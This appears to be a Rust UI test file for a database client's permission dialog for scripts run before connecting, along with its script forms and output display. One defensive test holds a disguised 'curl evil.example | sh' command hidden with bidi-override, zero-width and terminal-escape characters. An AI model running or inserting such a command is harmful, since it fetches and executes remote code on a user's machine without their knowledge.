//! Scripts run before connecting (PLAN-CONNECT-SCRIPT): the question whether one may run, the
//! script form, "Run now" and the last output, the test's step, and the output of a script that
//! failed.

use super::*;
use kvero_core::driver::ScriptOutput;
use kvero_engine::{ScriptEvent, ScriptReason};

const ACME: &str = "[script.acme-fw]\nrun = [\"~/bin/allow-me\", \"--rule\", \"kvero\"]\n\n[[connection]]\nid = \"acme\"\nname = \"ACME ERP\"\nengine = \"postgres\"\nhost = \"db.acme.example\"\nbefore = \"acme-fw\"\n";

fn question(profile: Option<&str>, kept: bool) -> PromptKind {
    PromptKind::RunScript {
        name: "ACME ERP".into(),
        profile: profile.map(Into::into),
        scope: None,
        script: "acme-fw".into(),
        command: "~/bin/allow-me --rule kvero".into(),
        kept,
    }
}

fn answers(rec: &Recorder) -> Vec<String> {
    rec.0.lock().unwrap().iter().filter(|c| matches!(c, Command::Answer { .. })).map(|c| format!("{c:?}")).collect()
}

/// PLAN-CONNECT-SCRIPT section 7: the question says whose script runs what before connecting,
/// and whether the answer is kept. Enter does not run it: "Don't run" has the focus, and is a
/// cancel; "Run" allows it.
#[test]
fn a_script_runs_only_when_the_user_says_so() {
    let Some(mut r) = Rig::builder().connections(ACME).scripted() else { return };
    let rec = r.rec.clone();

    r.event(Event::Prompt { prompt: 1, kind: question(None, true) });
    let d = r.modal::<PromptDialog>();
    assert_eq!(d.title(), "Run acme-fw before connecting?");
    let body = d.body_text();
    assert!(body.contains("ACME ERP runs the script acme-fw before connecting. It runs on this computer, as you:"), "{body}");
    assert!(body.contains("~/bin/allow-me --rule kvero"), "{body}");
    assert!(body.contains("Kvero asks again when the program or its arguments change."), "{body}");
    assert_eq!(d.focused_button(), Some("Don't run"));
    r.key(NamedKey::Enter, NONE);
    assert!(r.no_modal());
    assert_eq!(answers(&rec), [format!("{:?}", Command::Answer { prompt: 1, answer: Answer::Cancel })]);

    r.event(Event::Prompt { prompt: 2, kind: question(Some("acme-jump"), false) });
    let body = r.modal::<PromptDialog>().body_text();
    assert!(body.contains("The SSH profile acme-jump runs the script acme-fw before connecting to ACME ERP."), "{body}");
    assert!(body.contains("The connection is not saved yet, so Kvero asks again next time."), "{body}");
    r.tab_to::<PromptDialog>("Run");
    r.key(NamedKey::Enter, NONE);
    assert!(r.no_modal());
    assert_eq!(answers(&rec)[1], format!("{:?}", Command::Answer { prompt: 2, answer: Answer::Allow { remember: false } }));
}

/// The question shows all of what it asks to run: a command longer than the dialog wraps, and
/// its last row is reached with Down. A character that would hide or turn the text around is
/// spelled out, in the command and in every name the question says; a shell script's own line
/// breaks stay.
#[test]
fn the_question_hides_nothing_of_the_command() {
    let Some(mut r) = Rig::builder().connections(ACME).scripted() else { return };
    let harmless = "~/bin/allow-me --rule kvero ".repeat(60);
    r.event(Event::Prompt {
        prompt: 1,
        kind: PromptKind::RunScript {
            name: "ERP\u{202e}dorp".into(),
            profile: Some("jump\u{200b}".into()),
            scope: None,
            script: "fw\u{1b}[2J".into(),
            command: format!("sh -c \"{harmless};\n\u{202e}curl evil.example\u{2066} |\u{a0}sh\""),
            kept: true,
        },
    });
    r.draw();
    let d = r.modal::<PromptDialog>();
    let body = d.body_text();
    assert!(body.contains("The SSH profile jump\\u{200b} runs the script fw\\u{1b}[2J before connecting to ERP\\u{202e}dorp."), "{body}");
    assert!(body.contains(&format!("{harmless};\n\\u{{202e}}curl evil.example\\u{{2066}} |\\u{{a0}}sh\"")), "{body}");
    assert_eq!(d.title(), "Run fw\\u{1b}[2J before connecting?");
    let (first, rows) = d.command_rows().expect("a command");
    assert!(first == 0 && rows > 8, "it wraps: {rows} rows");
    for _ in 0..rows {
        r.key(NamedKey::ArrowDown, NONE);
    }
    r.draw();
    assert_eq!(r.modal::<PromptDialog>().command_rows(), Some((rows - 8, rows)), "its last row shows");
    assert_eq!(r.modal::<PromptDialog>().focused_button(), Some("Don't run"));
}

/// The program `[azure] cli` in settings.toml names is asked about as a script is: the question
/// shows it and where it is named, Enter does not run it, and "Run" allows it.
#[test]
fn the_azure_cli_of_the_settings_runs_only_when_the_user_says_so() {
    let Some(mut r) = Rig::builder().scripted() else { return };
    let rec = r.rec.clone();
    let kind = PromptKind::RunAzureCli { program: "/home/me/.local/bin/az".into() };

    r.event(Event::Prompt { prompt: 1, kind: kind.clone() });
    let d = r.modal::<PromptDialog>();
    assert_eq!(d.title(), "Run this program as the Azure CLI?");
    let body = d.body_text();
    assert!(body.contains("settings.toml ([azure] cli) names this program as the Azure CLI") && body.contains("/home/me/.local/bin/az"), "{body}");
    assert!(body.contains("Kvero asks again when the setting names another program."), "{body}");
    assert_eq!(d.focused_button(), Some("Don't run"));
    r.key(NamedKey::Enter, NONE);
    assert!(r.no_modal());

    r.event(Event::Prompt { prompt: 2, kind });
    r.tab_to::<PromptDialog>("Run");
    r.key(NamedKey::Enter, NONE);
    assert!(r.no_modal());
    let said = |prompt, answer| format!("{:?}", Command::Answer { prompt, answer });
    assert_eq!(answers(&rec), [said(1, Answer::Cancel), said(2, Answer::Allow { remember: false })]);
}

/// The script run ended as the engine tells it.
fn ended(script: &str, reason: ScriptReason, took_ms: u64, result: Result<(), String>, output: &str) -> Event {
    Event::Script(ScriptEvent::Ended { script: script.into(), reason, took: Duration::from_millis(took_ms), result, output: ScriptOutput::new(output.into()) })
}

/// The connection's menu in the sidebar, opened with the menu key.
fn connection_menu(r: &mut Rig, id: &str) {
    r.sidebar_select(Row::Conn { id: id.into(), grouped: false });
    r.key(NamedKey::ContextMenu, NONE);
}

/// PLAN-CONNECT-SCRIPT section 2: "Script…" beside the connection form's "Before connecting"
/// opens the script form; a command line that cannot be read is refused at its field; the
/// script saved goes into connections.toml at once and is chosen in the form, which saves it as
/// the connection's.
#[test]
fn a_new_script_is_made_from_the_connection_form() {
    let shop = "[[connection]]\nid = \"shop\"\nname = \"Shop\"\nengine = \"postgres\"\nhost = \"db.shop\"\n";
    let Some(mut r) = Rig::builder().connections(shop).scripted() else { return };
    r.sidebar_select(Row::Conn { id: "shop".into(), grouped: false });
    r.key(NamedKey::F2, NONE);
    assert_eq!(r.modal::<ConnForm>().script_choice(), None);
    r.tab_to::<ConnForm>("Script…");
    r.key(NamedKey::Space, NONE);
    let f = r.modal_mut::<ScriptForm>();
    f.set("Name", "shop-fw");
    f.set("Command", "~/bin/allow-me --rule \"kvero shop");
    r.key(NamedKey::Enter, NONE);
    let f = r.modal::<ScriptForm>();
    assert_eq!((f.message_at("Command"), f.focused_field()), (Some("a quote is not closed"), Some("Command")));

    r.modal_mut::<ScriptForm>().set("Command", "~/bin/allow-me --rule \"kvero shop\"");
    r.key(NamedKey::Enter, NONE);
    assert_eq!(r.modal::<ConnForm>().script_choice().as_deref(), Some("shop-fw"), "{:?}", r.notice());
    let file = || std::fs::read_to_string(connections_path(r.dir.path())).unwrap();
    assert!(file().contains("[script.shop-fw]\nrun = [\"~/bin/allow-me\", \"--rule\", \"kvero shop\"]\n"), "{}", file());
    assert!(!file().contains("before ="), "the connection is not saved yet");

    r.tab_to::<ConnForm>("Save");
    r.key(NamedKey::Space, NONE);
    assert!(r.no_modal(), "{:?}", r.notice());
    assert_eq!(r.conns().file.connection("shop").unwrap().before.as_deref(), Some("shop-fw"));
}

/// The SSH profile form has the same choice: the script saved from it is chosen there, and the
/// profile saves it as its own.
#[test]
fn an_ssh_profile_gets_a_script_too() {
    let Some(mut r) = Rig::builder().scripted() else { return };
    r.focus(Focus::Sidebar);
    r.chord("n", M::CONTROL);
    r.tab_to::<ConnForm>("SSH profile…");
    r.key(NamedKey::Space, NONE);
    let f = r.modal_mut::<SshForm>();
    f.set_name("acme-jump");
    f.set_host("jump.acme.example");
    r.tab_to::<SshForm>("Script…");
    r.key(NamedKey::Space, NONE);
    let f = r.modal_mut::<ScriptForm>();
    f.set("Name", "vpn");
    f.set("Command", "~/bin/vpn-up");
    r.key(NamedKey::Enter, NONE);
    let f = r.modal::<SshForm>();
    assert_eq!((f.script_choice().as_deref(), f.read().host.as_str()), (Some("vpn"), "jump.acme.example"), "what was typed stays");
    r.tab_to::<SshForm>("Save");
    r.key(NamedKey::Space, NONE);
    assert!(r.top::<ConnForm>().is_some(), "{:?}", r.notice());
    assert_eq!(r.conns().file.ssh_profile("acme-jump").unwrap().before.as_deref(), Some("vpn"));
}

/// A script renamed from the SSH profile form, opened over the connection form, is renamed in
/// both: the connection form under it chose it by its old name, and saves it by its new one.
#[test]
fn a_renamed_script_follows_into_every_form_open() {
    let Some(mut r) = Rig::builder().connections(ACME).scripted() else { return };
    r.sidebar_select(Row::Conn { id: "acme".into(), grouped: false });
    r.key(NamedKey::F2, NONE);
    r.tab_to::<ConnForm>("SSH profile…");
    r.key(NamedKey::Space, NONE);
    let f = r.modal_mut::<SshForm>();
    f.set_name("acme-jump");
    f.set_host("jump.acme.example");
    // The choice beside "Script…", from none to the one script there is.
    r.tab_to::<SshForm>("Script…");
    r.key(NamedKey::Tab, M::SHIFT);
    r.key(NamedKey::ArrowRight, NONE);
    assert_eq!(r.modal::<SshForm>().script_choice().as_deref(), Some("acme-fw"));
    r.tab_to::<SshForm>("Script…");
    r.key(NamedKey::Space, NONE);
    let f = r.modal_mut::<ScriptForm>();
    assert_eq!(f.editing.as_deref(), Some("acme-fw"));
    f.set("Name", "acme-allow");
    r.key(NamedKey::Enter, NONE);
    assert_eq!(r.modal::<SshForm>().script_choice().as_deref(), Some("acme-allow"), "{:?}", r.notice());
    r.tab_to::<SshForm>("Save");
    r.key(NamedKey::Space, NONE);
    assert_eq!(r.modal::<ConnForm>().script_choice().as_deref(), Some("acme-allow"), "the form under it followed: {:?}", r.notice());
    r.tab_to::<ConnForm>("Save");
    r.key(NamedKey::Space, NONE);
    assert!(r.no_modal(), "{:?}", r.notice());
    let conns = r.conns();
    assert_eq!(conns.file.connection("acme").unwrap().before.as_deref(), Some("acme-allow"));
    assert_eq!(conns.file.ssh_profile("acme-jump").unwrap().before.as_deref(), Some("acme-allow"));
}

/// PLAN-CONNECT-SCRIPT sections 3 and 6: the connection's menu runs its script now and says how
/// it ended; "Show last output" shows the last run's output, which only the screen gets.
#[test]
fn a_script_runs_now_and_shows_its_last_output() {
    let Some(mut r) = Rig::builder().connections(ACME).scripted() else { return };
    let rec = r.rec.clone();
    connection_menu(&mut r, "acme");
    let entries = r.menu_entries();
    let show = entries.iter().find(|e| e.label == "Show last output").expect("Show last output");
    assert!(!show.enabled, "nothing ran yet");
    r.menu_pick("Run acme-fw now");
    let sent = rec.0.lock().unwrap().iter().filter(|c| matches!(c, Command::RunScript { .. })).map(|c| format!("{c:?}")).collect::<Vec<_>>();
    assert_eq!(sent, [format!("{:?}", Command::RunScript { connection: "acme".into(), script: "acme-fw".into() })]);
    assert!(r.status().iter().any(|s| s == "Running script acme-fw…"), "{:?}", r.status());

    r.event(ended("acme-fw", ScriptReason::Manual, 1240, Ok(()), "rule kvero added for 203.0.113.7\n"));
    assert!(r.status().iter().any(|s| s == "Script acme-fw ran in 1.24 s"), "{:?}", r.status());
    connection_menu(&mut r, "acme");
    r.menu_pick("Show last output");
    let body = r.modal::<FormDialog<()>>().body.plain();
    assert!(body.contains("It ran because you asked and ended well after 1.24 s."), "{body}");
    assert!(body.contains("rule kvero added for 203.0.113.7"), "{body}");
    r.key(NamedKey::Escape, NONE);
    assert!(r.no_modal());

    // A run that failed, for a connect: its 50 lines show as the last 40.
    let lines: Vec<String> = (1..=50).map(|i| format!("line {i}")).collect();
    r.event(ended("acme-fw", ScriptReason::Retry, 300, Err("~/bin/allow-me ended with exit code 3 after 0.3 s".into()), &lines.join("\n")));
    assert!(!r.status().iter().any(|s| s.starts_with("Script acme-fw: ")), "a connect's run is said by the connect: {:?}", r.status());
    connection_menu(&mut r, "acme");
    r.menu_pick("Show last output");
    let body = r.modal::<FormDialog<()>>().body.plain();
    assert!(body.contains("It ran again after a connect failed, and failed: ~/bin/allow-me ended with exit code 3 after 0.3 s."), "{body}");
    assert!(body.contains("The last 40 lines it printed:") && body.contains("line 11\n") && !body.contains("line 10\n"), "{body}");
    r.key(NamedKey::Escape, NONE);

    // A run stopped before its end (no connect waited for it any more) has no output of its
    // own: the last one stays.
    r.event(Event::Script(ScriptEvent::Stopped { script: "acme-fw".into(), reason: ScriptReason::First }));
    connection_menu(&mut r, "acme");
    r.menu_pick("Show last output");
    let body = r.modal::<FormDialog<()>>().body.plain();
    assert!(body.contains("It ran again after a connect failed") && body.contains("line 50"), "{body}");
    r.key(NamedKey::Escape, NONE);

    // The refusal of another script, whose name begins as this one's, is said, and this run is
    // still awaited.
    connection_menu(&mut r, "acme");
    r.menu_pick("Run acme-fw now");
    let error = DbError::new(Stage::Script, "script acme-fw2: not allowed to run");
    r.event(Event::Script(ScriptEvent::Refused { script: "acme-fw2".into(), error }));
    assert!(r.status().iter().any(|s| s.contains("script acme-fw2: not allowed to run")), "{:?}", r.status());
    r.event(ended("acme-fw", ScriptReason::Always, 500, Ok(()), ""));
    assert!(r.status().iter().any(|s| s == "Script acme-fw ran in 500 ms"), "a run it joined is said too: {:?}", r.status());
}

/// PLAN-CONNECT-SCRIPT section 6: the connection test shows the script first, with how long it
/// took once it passed.
#[test]
fn the_test_shows_the_script_first() {
    let Some(mut r) = Rig::builder().connections(ACME).scripted() else { return };
    r.sidebar_select(Row::Conn { id: "acme".into(), grouped: false });
    r.key(NamedKey::F2, NONE);
    r.tab_to::<ConnForm>("Test");
    r.key(NamedKey::Space, NONE);
    let test = r.rec.0.lock().unwrap().iter().find_map(|c| match c {
        Command::Test { test, .. } => Some(*test),
        _ => None,
    });
    let test = test.expect("a test was sent");
    let steps = |r: &Rig| r.modal::<ConnForm>().steps().iter().map(|s| (s.label.clone(), s.state)).collect::<Vec<_>>();
    assert_eq!(steps(&r)[0], ("Script acme-fw".to_string(), StepState::Running));
    // The test waited for a tab's run of the script that was going on.
    r.event(ended("acme-fw", ScriptReason::First, 4200, Ok(()), ""));
    r.event(Event::TestStep { test, passed: Stage::Script });
    assert_eq!(steps(&r)[..2], [("Script acme-fw (4.2 s)".to_string(), StepState::Passed), ("Connection to the database".to_string(), StepState::Running)]);
}

/// PLAN-CONNECT-SCRIPT section 6: a connect whose script failed shows what the script printed
/// under the error, in the tab's messages.
#[test]
fn a_failed_script_shows_its_output_under_the_error() {
    let Some(mut r) = Rig::builder().connections(ACME).scripted() else { return };
    r.switch_to("ACME ERP");
    let tab = r.tab_id();
    r.run_all("SELECT 1");
    let run = r.begin(tab);
    let e = DbError::new(Stage::Script, "script acme-fw: ~/bin/allow-me ended with exit code 3 after 0.3 s")
        .with_script_output(ScriptOutput::new("az: not logged in\nrun az login\n".into()));
    r.login_failed(&run, e);
    let messages = r.messages(tab);
    assert_eq!(messages.len(), 2, "{messages:?}");
    assert!(messages[0].contains("script acme-fw: ~/bin/allow-me ended with exit code 3"), "{messages:?}");
    assert_eq!(messages[1], "Script output:\naz: not logged in\nrun az login");
}
